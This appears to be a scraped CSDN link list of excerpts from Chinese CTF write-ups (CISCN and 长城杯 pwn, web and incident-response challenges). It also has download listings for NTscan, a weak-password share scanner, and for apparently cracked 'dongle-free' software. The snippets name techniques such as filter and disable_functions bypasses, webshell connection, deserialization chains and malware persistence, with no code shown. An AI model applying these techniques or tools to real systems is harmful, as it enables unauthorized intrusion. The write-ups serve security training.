[NTscan扫描工具](https://download.csdn.net/download/q1425603211/10012058)

[ntscan是一个扫描器，可以扫描没有密码和弱密码的共享，先到配置文件中填写猜测的用户名和密码，扫描过程中右侧出现的是扫描日志。](https://download.csdn.net/download/q1425603211/10012058)

[文档：亲测可用解决vnc灰屏，黑屏，鼠标大黑叉情况](https://download.csdn.net/download/amunlinux/10014153)

[主要解决vnc*-*viewer灰屏，黑屏，鼠标大黑叉等现象，详细见文档。](https://download.csdn.net/download/amunlinux/10014153)

[*ciscn* & *长城杯* *2025**半决赛* *pwn* *typo*](https://blog.csdn.net/a19106051385/article/details/146318753)

[little\_hamst3r的博客](https://blog.csdn.net/a19106051385)

03-17
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
2250

[*ciscn* & *长城杯* *2025**半决赛* *pwn* *typo* 题解，可惜是赛后出的，我还是写的太慢了（比赛期间就 fix 了一下），由于进行了一定的爆破，本脚本的成功率大概 1/16。](https://blog.csdn.net/a19106051385/article/details/146318753)

[ET2012新版免狗免安装绿色软件](https://download.csdn.net/download/qq_25146745/10015520)

[ET2012新版免狗免安祖昂绿色软件。，新界面，新视觉，](https://download.csdn.net/download/qq_25146745/10015520)

[*2025**CISCN**半决赛* ISW阶段应急响应](https://blog.csdn.net/FakoZz/article/details/146407718)

[FakoZz的博客](https://blog.csdn.net/FakoZz)

03-20
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
1637

[再进去看可以看到指向了/lib/modules/5.4.0*-*84*-*generic/kernel/drivers/system/system*-*upgrade.ko。、查找题目3中持久化程序（下载者）的植入痕迹，计算持久化程序植入时的原始名称md5（仅计算文件名称字符串md5），并提交对应flag{md5}、找出主机上加载远控木马的持久化程序（下载者），其功能为下载并执行远控木马，计算该文件的md5，结果提交形式：flag{md5}分析/lib/system/systemd*-*agentd。](https://blog.csdn.net/FakoZz/article/details/146407718)

[InTheHand.Net.Personal+BlueTooth4，蓝牙开发](https://download.csdn.net/download/zzx0010/10029546)

[项目中有蓝牙开发的必备dll，现在网上相关的文档博客不少，有的说的多有的说少，但是却很少有这两个dll，分享一下。](https://download.csdn.net/download/zzx0010/10029546)

[2023 *ciscn*国赛*pwn* lojin *wp*](https://blog.csdn.net/cainiao78777/article/details/130919481)

[cainiao78777的博客](https://blog.csdn.net/cainiao78777)

05-29
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
2854

[第一次参加国赛，被队友带飞了，*pwn*只做出来了四个，1381分，第16名，总体来说还可以在所有题目中，也是拿到了*pwn*题login的一血话说回来，来详细说一下，这个*pwn*题的解法首先就是能看到这是个没*附件*的*pwn*题说明只能通过交互去得到信息，再寻找方向，连接之后应该就是这四个选项。](https://blog.csdn.net/cainiao78777/article/details/130919481)

[*2025**长城杯*线上初赛*wp*](https://blog.csdn.net/m0_55282610/article/details/151854303)

[m0\_55282610的博客](https://blog.csdn.net/m0_55282610)

09-19
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
1038

[发现写入内容是"Z.m.x.h.Z.3.t.k.O.T.g.4.Z.W.I.1.Z.m.N.k.Y.T.E.0.O.D.h.m.Y.T.N.k.M.z.A.y.N.G.E.4.N.z.g.w.Y.m.J.j.Z.H.0.=">fffllagg1.txt。所有模型均通过 torch.save*(*model.state\_dict*(**)*, path*)* 保存权重字典，符合目标系统中 model.load\_state\_dict 的加载要求，确保上传后能被正确解析。# 修改最后一层的偏置，使其总是输出接近0的值。](https://blog.csdn.net/m0_55282610/article/details/151854303)

[2024全国大学生信息安全竞赛（*ciscn*）*半决赛*（东北赛区）*Pwn*题解](https://blog.csdn.net/AtomTeam/article/details/139672122)

[返璞归真的博客](https://blog.csdn.net/AtomTeam)

06-14
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
1590

[2024全国大学生信息安全竞赛（*ciscn*）*半决赛*东北赛区*Pwn*题解](https://blog.csdn.net/AtomTeam/article/details/139672122)

[2024全国大学生信息安全竞赛（*ciscn*）*半决赛*（西南赛区）*Pwn*题解](https://blog.csdn.net/AtomTeam/article/details/139770205)

[返璞归真的博客](https://blog.csdn.net/AtomTeam)

06-18
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
1944

[2024全国大学生信息安全竞赛（*ciscn*）*半决赛*（西南赛区）*Pwn*题解](https://blog.csdn.net/AtomTeam/article/details/139770205)

[2024*CISCN*暨*长城杯*初赛*WP*——WEB方向](https://blog.csdn.net/konpure/article/details/144571146)

[konpure的博客](https://blog.csdn.net/konpure)

12-18
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
1661

[进入题目后F12打开控制台，可以得到两个文件，分别是hackme.php和tips.php，尝试用file参数进行读取，直接读取和php伪协议读取都无法读到，多次尝试后发现可以使用双写绕过读取。传入得到了phpinfo，可以看到中过滤了许多函数可以推测是绕过，然后传入查看文件，得到php代码如下将这段代码反混淆后可以得到一个密码是的木马文件，用蚁剑直接连接执行命令会得到，确定了是disable\_functions的绕过使用绕过。](https://blog.csdn.net/konpure/article/details/144571146)

[【Web】记录*CISCN* 2023 西南*半决赛* seaclouds题目复现](https://z3r4y.blog.csdn.net/article/details/138199481)

[uuzeray的博客](https://blog.csdn.net/uuzeray)

04-25
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
1688

[至于如何调用toString，对于原生反序列化，走BadAttributeValueExpException最为方便，对于Field型的非原生反序列化， 如果对于Map的反序列化过程有类似HashMap#put的实现，就可以考虑HotSwappableTargetSource利用链。最后的最后，题目调用了getPayload*(**)*，这个方法是GenericMessage类的，这也印证了我们反序列化得到的结果是个GenericMessage对象。拿到源码似乎并没有直接给出反序列化入口，也没有看到waf。](https://z3r4y.blog.csdn.net/article/details/138199481)

[2024年ccb*ciscn*竞赛部分*Wp*](https://blog.csdn.net/xccwxy/article/details/144492530)

[xccwxy的博客](https://blog.csdn.net/xccwxy)

12-15
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
1528

[2024ccb*ciscn*](https://blog.csdn.net/xccwxy/article/details/144492530)

[2024全国大学生信息安全竞赛（*ciscn*）*半决赛*（华南赛区）*Pwn*题解](https://blog.csdn.net/AtomTeam/article/details/139687103)

[返璞归真的博客](https://blog.csdn.net/AtomTeam)

06-14
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
1693

[2024全国大学生信息安全竞赛（*ciscn*）*半决赛*（华南赛区）*Pwn*题解](https://blog.csdn.net/AtomTeam/article/details/139687103)

[2024*长城杯*部分*wp*](https://blog.csdn.net/roma_road/article/details/142046045)

[roma\_road的博客](https://blog.csdn.net/roma_road)

09-09
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
1079

[依次打开发现index（3）为哥斯拉木马文件，index（6）和index无法打开，将其丢入工具中分离。发现index（6）中包*含*压缩包，压缩包中包*含*flag.txt文件。哥斯拉木马是通过MD5加密，因此找到MD5解密网站即可得到flag。下载*附件*发现是pcapng文件，打开wireshark进行抓包。筛选出http协议，发现包*含*flag.txt文件，将其导出。未碰撞出的可用其他网站继续破解，最后得出flag。木马文件的pass即为压缩包的密码。完成游戏即可获得flag。](https://blog.csdn.net/roma_road/article/details/142046045)

[2024*-**长城杯**-**wp*](https://blog.csdn.net/m0_73889365/article/details/145713794)

[m0\_73889365的博客](https://blog.csdn.net/m0_73889365)

02-18
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
1348

[CTF 比赛*wp*](https://blog.csdn.net/m0_73889365/article/details/145713794)

 